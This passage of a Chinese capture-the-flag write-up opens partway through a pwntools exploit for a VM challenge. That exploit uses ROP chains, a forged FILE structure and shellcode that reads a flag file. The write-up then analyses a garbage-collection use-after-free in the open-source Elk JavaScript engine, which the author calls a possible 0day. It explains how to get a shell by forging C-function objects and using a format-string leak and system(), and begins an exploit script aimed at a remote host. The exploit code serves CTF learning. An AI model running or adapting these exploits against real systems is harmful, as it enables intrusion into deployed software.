0x2345c0
 
+
 
0xe0

print
(
'libc:'
,
 
hex
(
libc
.
address
)
)

if
 debug
:

 p
.
sendline
(
)

for
 i 
in
 
range
(
7
)
:

 gen_code
(
XOR_RRK_ADDI
)

send_code
(
)

run_code
(
)

if
 debug
:

 p
.
sendline
(
)

 

# 布置fake_io以及shellcode

gen_code
(
0
)

rdx_ret 
=
 libc
.
address 
+
 
0x0000000000048c92

rsp_ret 
=
 libc
.
address 
+
 
0x000000000003cc45

rdi_ret 
=
 libc
.
address 
+
 
0x000000000011b87a

rsi_ret 
=
 libc
.
address 
+
 
0x000000000005c207

wfile_jump 
=
 libc
.
address 
+
 
0x232228

rop_heap 
=
 base 
+
 
0x4060
 
+
 
0x100

garbage 
=
 base 
+
 
0x4060
+
0x3000

stderr 
=
 fake_io_addr

# rop调用mprotect(elf_addr, 0x10000, 7) + jmp shellcode

payload 
=
 p64
(
rdi_ret
)
 
+
 p64
(
base
)
 
+
 p64
(
rsi_ret
)
 
+
 p64
(
0x10000
)
 
+
 p64
(
rdx_ret
)
 
+
 p64
(
7
)
 
+
 p64
(
libc
.
symbols
[
'mprotect'
]
)

payload 
+=
 p64
(
base 
+
 
0x4060
 
+
 
0x200
)

# shellcode内容大致就是打开flag文件，读取flag内容到内存中，一次8字节的遍历flag并调用sigqueue函数发送flag给父进程

shell 
=
 
f"""
 mov rsp, 
{
hex
(
garbage
)
}

 mov rdi, 
{
hex
(
garbage
)
}

 mov rsi, 
{
hex
(
u64
(
b'.///flag'
)
)
}

 mov [rdi], rsi
 mov rsi, 0
 mov rax, 2
 syscall
 mov rdi, rax
 mov rsi, 
{
hex
(
garbage
)
}

 mov rdx, 0x100
 xor rax, rax
 syscall
 mov r8, rsi
 mov rdi, 
{
hex
(
base
+
0x4010
)
}

 mov rbx, [rdi]
 mov rdi, 0x80000000
 xor rbx, rdi
 mov rcx, rax
loop:
 cmp rcx, 0
 jle out
 mov rdx, [r8]
 mov rdi, rbx
 mov rsi, 35
 mov rax, 
{
hex
(
libc
.
symbols
[
'sigqueue'
]
)
}

 push rcx
 push r8
 call rax
 pop r8
 pop rcx
 add r8, 8
 sub rcx, 8
 jmp loop

out:
 ret
"""

shellcode 
=
 asm
(
shell
)
.
ljust
(
0x100
,
 
b'\x00'
)

# IO链，自己的模板，但是有一点偏差，动调改了一些内容。

fake_io 
=
 flat
(

 
{
 
 
0x0
:
b' \xff;sh;'
,

 
0x8
 
:
 p64
(
rsp_ret
)
,

 
0x10
:
 p64
(
rop_heap
)
,

 
0x18
:
 
0
,

 
0x20
:
p64
(
garbage
)
,

 
0x28
:
p64
(
garbage
+
1
)
,

 
0x30
:
0
,

 
0x38
:
p64
(
garbage
)
,

 
0x88
:
p64
(
stderr
+
0xf0
)
,

 
0x90
:
p64
(
libc
.
symbols
[
'setcontext'
]
)
,

 
0xa0
:
p64
(
stderr
)
,

 
0xa8
:
p64
(
rdx_ret
)
,

 
0xd8
:
p64
(
wfile_jump
)
,

 
0xe0
:
p64
(
stderr
+
0x28
)
,

 
0xc0
:
0
,

 
0x100
:
 payload
,

 
0x200
:
 shellcode
 
}
,
 filler 
=
 
'\x00'

)

# 将fake_io和shellcode写入

cnt 
=
 
0

for
 i 
in
 
range
(
0
,
 
len
(
fake_io
)
,
 
8
)
:

 udata 
=
 u64
(
fake_io
[
i
:
i
+
8
]
)

 
if
 udata 
==
 
0
:

 
continue

 gen_code
(
XCHG_STACK
,
 udata 
&
 
(
2
**
32
-
1
)
,
 
1
,
 
1
,
 i
)

 gen_code
(
XCHG_STACK
,
 udata 
>>
 
32
,
 
1
,
 
1
,
 i
+
4
)

 
if
 cnt 
>=
 
0x60
:

 send_code
(
)

 run_code
(
)

 cnt 
=
 
0

# 篡改tail

gen_code
(
XCHG_STACK
,
 
(
0x418
+
0x40
)
//
8
 
<<
 
0x10
,
 
1
,
 
1
,
 
0xFFFF
)

send_code
(
)

run_code
(
)

# vm->stack指向pid

code 
=
 p64
(
base 
+
 
0x4010
)

send_code
(
)

# pid最高位+1并重新写入，触发stderr。

gen_code
(
XOR_RSK_ADDI
,
 
0x80000000
,
 
5
,
 
5
,
 
0
)

gen_code
(
XOR_RRK_ADDI
)

gen_code
(
XOR_RRK_ADDI
,
 
0
,
 
4
,
 
5
,
 
0
)

send_code
(
)

run_code
(
)

p
.
interactive
(
)
```

decode.py

```python
from
 pwn 
import
 
*

nums 
=
 
[

5067749574813968716
,

3702626779151950459
,

3708205637719519283
,

7088502412279968863
,

6879656853783934069
,

7161911109394511670
,

3617296731163997238
,

7365129462672995632
,

3631361667481429048
,

2685

]

data 
=
 
b''
.
join
(
p64
(
x
)
 
for
 x 
in
 nums
)

print
(
data
)

print
(
data
.
rstrip
(
b'\x00'
)
.
decode
(
errors
=
'ignore'
)
)
```

### Elk

赛后写wp二次分析的时候才发现这个是github上的开源项目，有一个 float类型混淆 的issue，不清楚出题人本意是否是对该漏洞进行利用。

本人在最开始分析时也注意到了这个float问题，但是经验不足没想出其特殊的利用方式，就开始找寻其他可利用漏洞。幸运的是，本人找到了一个也许是非预期的漏洞并成功进行了利用，因为未出现在该github的issue上，姑且也算是一个0day？

题目分析

自实现的js解析器，main函数先通过js_set设置T_CFUNC类型变量到global中，之后循环读取数据并调用js_eval执行。

js_print和js_exit分别对应输出js变量内容和退出。

js_eval函数先初始化js结构体，并调用js_stmt进行逐行处理。

js结构体内容实际上代码中是有注释的，也可以直接根据功能点分析，其中比较重要的内容如下：

```javascript
js
-
>
size 表示内存大小
js
-
>
gct 表示触发gc机制的最少已分配内存大小，即总分配内存达到js
-
>
gct就触发gc
js
-
>
mem 表示js内存
js
-
>
scope 当前的作用域，使用的是js类型obj类型，即标准obj加了个前向作用域指针（后续会分析到）。

''
'
下面五个一般组合在一起使用，比如解析代码
"test=1234;"
时，
next会逐个解析t、e、s、t，然后将js
-
>
tlen设置为
4
，js
-
>
toff设置为
0
，
js
-
>
pos设置为
4
，js
-
>
tok表示test的类型，这里是变量所以为
TOK_IDENTIFIER

''
'
js
-
>
code 表示js代码指针，pos和toff都是相对于code的偏移值。
js
-
>
pos 表示当前准备解析的token偏移
js
-
>
toff 表示上一个解析的token偏移
js
-
>
tlen 表示上一个解析的token的长度
js
-
>
tok 表示上一个解析的token类型，例如
let
关键词就是
TOK_LET

js
-
>
consumed 表示上一次next解析的token是否被解释完，如果解释完就需要继续解释下一个token，此时将consumed置
1
。consumed为
0
会让next函数始终返回上次解析的token。
js
-
>
brk 和
C
的brk一样，内存分配的下边界，每次分配n内存就将brk
+=
n。
```

继续分析next函数，可以看到next解析完token后会在此处进入switch分支，从而进行token解释。

在了解解释过程之前，需要先了解该框架中js变量类型的底层构造，在其C语言实现中，js的类型分为两种，一种是内存实体类型，一种是普通类型。

所有类型都集中在如下enum中，其中T_OBJ、T_PROP、T_STR都是实体类型，其他都是普通类型。

```cpp
enum
 
{

 
// IMPORTANT: T_OBJ, T_PROP, T_STR must go first. That is required by the

 
// memory layout functions: memory entity types are encoded in the 2 bits,

 
// thus type values must be 0,1,2,3

 T_OBJ
,
 T_PROP
,
 T_STR
,
 T_UNDEF
,
 T_NULL
,
 T_NUM
,
 T_BOOL
,
 T_FUNC
,
 T_CODEREF
,

 T_CFUNC
,
 T_ERR

}
```

实体类型变量在内存中有自己独立的实体内存块，其前四字节内容如下：

```javascript
0
-
1
 bit 表示类型，
0
是
T_OBJ
，
1
是
T_PROP
，
2
是
T_STR
。

2
-
31
 bit 表示特殊参数，其中
T_OBJ
类型的参数为其property的偏移，
T_PROP
类型的参数为其指向的下一个property的偏移，
T_STR
类型的参数为字符串长度。
```

而四字节之后则是实体类型变量的值，其形式各不相同，内容如下：

```javascript
T_OBJ
类型的值为
4
字节：
 
0
-
3
 
byte
:
 parent# 即前一个scope obj的指针，普通obj其值为
0
，scope obj用来表示作用域，比如
"{}"
包裹的块都是一个新的作用域，因此每个域都得有一个scope 
obj。global是根作用域，在最开始时就通过mkobj
(
js
,
 
0
)
创建了。

T_PROP
类型的值：
 
0
-
3
 
byte
:
 key offset# 其property名称指针，类型是
T_STR
。
 
4
-
11
 
byte
:
 value# 存放的变量值。

T_STR
类型的值：
 
0
-
n byte
:
 char array# 存放的字符串内容，n为前面的特殊参数值 。
```

而非实体类型，它在内存中是没有实体内存块的，只能依附于T_PROP类型的实体内存块，即前面所讲的value，如下所示：

```javascript
0
-
47
 bit 变量值，比较特殊的是
T_CFUNC
，值直接存的是
C
函数真实地址。

48
-
52
 bit 变量类型，对应前面的
enum
。

52
-
63
 bit 特殊值，如果是
T_NUM
即浮点类型，就是普通值，其他情况则该特殊值必须为
0x7FF
。
这里存在问题，就是浮点类型特殊值位也可以是
0x7FF
从而导致类型混淆，不过利用可能比较困难。
```

对于obj和prop的关系，以及scope obj关系如下：

通过这张图也能看到，property的value也可以是实体类型变量的指针，其格式和非实体变量一致，只是值替换成了指针。

当我们通过如下JS代码访问变量a时

```javascript
let
 b 
=
 a
;
```

实际上执行的是如下操作：

```javascript
key 
=
 
"a"

scope_object 
=
 js
-
>
scope

while
 
scope_object
:

 property 
=
 scope_object
-
>
property
 
while
 
property
:

 
if
 property
.
key 
==
 key
:

 
return
 property
.
value
 property 
=
 property
.
next
 scope_object 
=
 scope_object
.
prev_scope

return
 error
```

了解完变量的表现形式和结构之后，我们继续分析先前的解释流程，首先是我们的js_block函数。

当我们使用”{}”包裹我们的代码时，会进入一个新的作用域。js_block函数则是通过mkscope函数进行作用域的创建，同样使用delscope回到上一个作用域。创建之后会继续进行和先前一样的行解析。

可以看到mkscope函数创建了新的obj，并为其赋值了prev指针指向前一个作用域obj，然后将其赋值给js->scope，而mkscope则是直接修改js->scope为上一个作用域obj，从而抛弃了先前作用域obj。

根据前面的变量结构分析可以知道，我们在”{}”中使用的变量，都属于这个新的scope obj，当我们退出作用域时，scope obj被抛弃，其对应的局部变量也会被抛弃。

抛弃的变量短时间内并不会被回收，而是等到内存使用边界js->brk达到了gc最低额度js->gct时，统一调用js_gc进行回收。

js_gc函数会调用js_mark_all_entities_for_deletion函数标记内存中所有的实体内存，将其标记为待释放，再调用js_unmark_used_entities遍历所有作用域的所有实体变量，将其标记为不可释放，最后调用js_delete_marked_entities进行释放操作。

js_mark_all_entities_for_deletion函数可以清晰的看到gc是直接遍历整个内存，并将所有实体变量都标记为GCMASK。

js_unmark_used_entities函数则是遍历所有scope，并调用js_unmark_entity对 scope obj 进行遍历。

js_unmark_entity函数对不同实体变量类型进行遍历处理，将所有遍历到的变量都解GCMASK标记。

最后js_delete_marked_entities进行平移操作，通过offset纠正实现平移，最后所有正在使用的变量全都会平移到一起，之间不再存在待释放变量。

了解完GC我们继续分析js_expr函数，该函数的作用是处理当前所有的表达式，它会逐层递归判断当前token是否为 a+b 之类的对应形式，若是就会进行相关处理。

期间他还会调用js_call_dot函数，处理’.’运算即获取某个变量的property值，又或者处理call运算即函数调用。

这部分都集中在do_op函数中，可以看到call会调用do_call_op，dot则是调用do_dot_op.

do_call_op函数会解析函数变量，解析参数变量并选择对应的call_js或者call_c函数处理，这里我们如果能够劫持T_CFUNC类型的变量，亦或者构造类型混淆使得T_CFUNC变量值被改变，即可实现rip劫持。

call_js函数也存在和js_block一样的mkscope以及delscope的操作，它会调用js_eval执行函数内的代码。

查看js_return函数能够发现他这里是直接将结果变量作为res进行返回，返回的res对应于call_js获取到的res，而call_js在获取到res后会调用delscope回到上一个作用域，而他这里并没有将变量保存在切换后的作用域就继续解释执行了。

在js_expr中，处理逻辑是有先后顺序的，比如 a().c = b() 会优先执行 a() 的解析获取返回值后再获取 c 的property，再去调用 b() 获取返回值，再去赋值给 a().c 。

这个过程中 a() 的返回变量始终没有保存在当前作用域中，而a函数返回后其作用域内的所有局部变量已经被抛弃，包括返回变量，此时它将是一个悬垂变量，这个时候继续执行我们的 b() ，若b函数触发了gc回收机制会使得这个悬垂变量被释放，之后再进行赋值时则会对已经释放或者重新使用的空间进行修改，造成UAF。

漏洞利用

了解了漏洞原理就需要进行构造了，根据先前分析我们已经知道了变量结构和gc回收机制。这意味着我们可以通过 堆风水+GC 的方式将任意一个实体变量挪到我们准备修改的区域，再通过控制函数返回值选择修改的内容，从而进行实体变量劫持。

我们可以篡改这里的 Property Pointer ，进行property指针的劫持，将其劫持到我们可控的T_STR变量字符串内存上，就能伪造JS的T_PROP变量，从而伪造任意变量。我们直接伪造T_CFUNC变量让其执行任意函数从而实现RIP劫持。

不过首先我们需要泄露地址信息，根据print函数，能够发现它会调用tostr将传入的变量转成string类型，这里会将CFUNC的地址信息直接打印出来，由此我们能够获取到ELF基地址。

根据call_c函数，我们可以知道它会将参数的变量值塞进js->mem末尾，并将指针作为第二个参数传入。

而js_mkerr函数的第二个参数又刚好是format。

由此我们可以通过控制传入参数的值，实现格式化字符串利用，从而泄露libc基地址。

最后我们再修改两个CFUNC指向gets和system，调用gets往js结构体上写入内容，因为前8字节都暂时用不到，破坏也不会影响正常执行，我们可以将其修改成’/bin/sh’，之后再调用system即可getshell。

exp.py

```python
# Author: 0rb1t

from
 pwn 
import
 
*

import
 sys

import
 struct

def
 
u64_to_double
(
x
)
:

 
return
 struct
.
unpack
(
'<d'
,
 struct
.
pack
(
'<Q'
,
 x
)
)
[
0
]

def
 
double_to_u64
(
f
)
:

 
return
 struct
.
unpack
(
'<Q'
,
 struct
.
pack
(
'<d'
,
 f
)
)
[
0
]

def
 
hexbyte
(
b
)
:

 s 
=
 
''

 
for
 c 
in
 b
:

 s 
+=
 
'\\x'
+
hex
(
c
)
[
2
:
]
.
rjust
(
2
,
 
'0'
)
 
 
return
 s

commond 
=
 
0

fname 
=
 
''

if
 
len
(
sys
.
argv
)
 
==
 
3
:

 commond 
=
 
int
(
sys
.
argv
[
2
]
)

 fname 
=
 sys
.
argv
[
1
]

else
:

 
print
(
"Missing parameters."
)

 sys
.
exit
(
1
)

if
 commond 
==
 
0
:

 p 
=
 process
(
fname
)

elif
 commond 
==
 
1
:

 p 
=
 gdb
.
debug
(
fname
,
 
'b elk.c:751'
)

elif
 commond 
==
 
2
:

 p 
=
 remote
(
'1.95.71.133'
,
 
8890
)

 

'''
pwndbg> x/10gx 0x7fe64b9021d4
0x7fe64b9021d4: 0x000000000000019c 0x000000630000000a
0x7fe64b9021e4: 0x0000016400000001 0x3ff0000000000000
0x7fe64b9021f4: 0x000000640000000a 0x0000017c0000016d
0x7fe64b902204: 0x4000000000000000 0x000000650000000a
0x7fe64b902214: 0x0000019400000185 0x4008000000000000
pwndbg>
0x7fe64b902224: 0x000000630000000a 0x000001ac0000014d
0x7fe64b902234: 0x7ff000000000015c 0x0000000000000000
0x7fe64b902244: 0x0000000000000000 0x0000000000000000
0x7fe64b902254: 0x0000000000000000 0x0000000000000000
0x7fe64b902264: 0x0000000000000000 0x0000000000000000

8 obj + (8 key str + 4 prop_head + 4 key_off + 8 value) * n
'''

# p.sendlineafter('>', 'print(print);')

# 利用漏洞修改obj的property指针为预可控内存

with
 
open
(
"./exp.js"
,
 
"r"
)
 
as
 f
:

 payload 
=
 f
.
read
(
)

payload 
=
 payload
.
replace
(
'0r0rb1t'
,
 
str
(
u64_to_double
(
0x6B4
)
)
)

l 
=
 
len
(
payload
)

l 
=
 
(
l 
+
 
2
)
 
//
 
3
 
*
 
3
 
+
 
1

payload 
=
 payload
.
ljust
(
l
,
 
'\n'
)

p
.
sendlineafter
(
'>'
,
payload
)

p
.
recvuntil
(
'unc_'
)

base 
=
 
int
(
p
.
recvuntil
(
'"'
,
 drop
=
True
)
,
 
16
)
-
0x1239

print
(
'elf:'
,
 
hex
```
